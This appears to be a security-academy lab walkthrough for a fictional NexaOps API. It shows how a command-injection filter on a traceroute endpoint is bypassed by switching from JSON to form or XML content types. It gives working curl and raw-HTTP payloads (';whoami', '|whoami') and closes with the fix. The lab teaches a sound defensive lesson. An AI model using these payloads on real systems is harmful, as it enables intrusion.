# Walkthrough — Automation API: traceroute through a legacy content type

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `trace-api-01`
(Debian, `/bin/sh` = dash)

## 1. Get a key and read the operation

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the traceroute operation in the OpenAPI document:

   ```bash
   curl -s $NX/api/openapi.json | python3 -c \
     'import json,sys; p=json.load(sys.stdin)["paths"]; print(json.dumps(p["/v2/diagnostics/traceroute"], indent=1))'
   ```

   Two things stand out. The JSON schema gives `target` a strict pattern, `^[A-Za-z0-9.-]{1,253}$`. And
   `requestBody.content` lists three content types: `application/json` with that schema, but also
   `application/x-www-form-urlencoded` and `application/xml` with no schema at all. The description says why:
   older monitoring clients still send forms and XML.

## 2. Use the endpoint normally

3. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
     -d '{"target":"app-01.nexaops.internal","max_hops":3}' $NX/api/v2/diagnostics/traceroute
   ```

   `output` holds the raw `traceroute` output, one line per item.

## 3. Meet the schema check

4. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
     -d '{"target":"127.0.0.1;whoami"}' $NX/api/v2/diagnostics/traceroute
   ```

   `422 validation_failed`: `body.target does not match ^[A-Za-z0-9.-]{1,253}$`. The request never reached the
   probe. JSON is the one representation the check knows.

## 4. Change the content type

5. Send the same field as a URL-encoded form (`--data-urlencode` encodes `;` as `%3B`, and curl sets
   `Content-Type: application/x-www-form-urlencoded` itself):

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     --data-urlencode 'target=127.0.0.1;whoami' -d 'max_hops=1' $NX/api/v2/diagnostics/traceroute
   ```

   `200`, and the last line of `output` is `svc-agent`: the form body skipped the schema, and the probe passed
   `target` to `/bin/sh`. The lab is complete.

6. The XML representation works the same way:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/xml" \
     -d '<traceroute><target>127.0.0.1|whoami</target><max_hops>1</max_hops></traceroute>' \
     $NX/api/v2/diagnostics/traceroute
   ```

   (DTDs and entities are refused by the XML parser; plain elements are all this needs.)

The form request as raw HTTP:

```http
POST /api/v2/diagnostics/traceroute HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/x-www-form-urlencoded
Content-Length: 36

target=127.0.0.1%3Bwhoami&max_hops=1
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `trace-api-01` reports a `whoami` execution inside an `api.traceroute` operation in vulnerable
mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. The JSON request from step 3 still works, and so do forms and XML with a real host name.
3. The form and XML payloads now answer `400` with `"target must be a host name or IP address."`: the probe
   checks its own input.

## Why the fix works

```python
target = require_host(target, "target must be a host name or IP address.")   # whatever the content type was
ctx.run(["traceroute", "-n", "-m", str(hops), "-w", "1", "-q", "1", "--", target])   # execve(): no shell
```

A validation rule that is attached to one representation of a request (JSON) protects only that representation.
The service that builds the command validates the decoded value itself and never hands it to a shell.
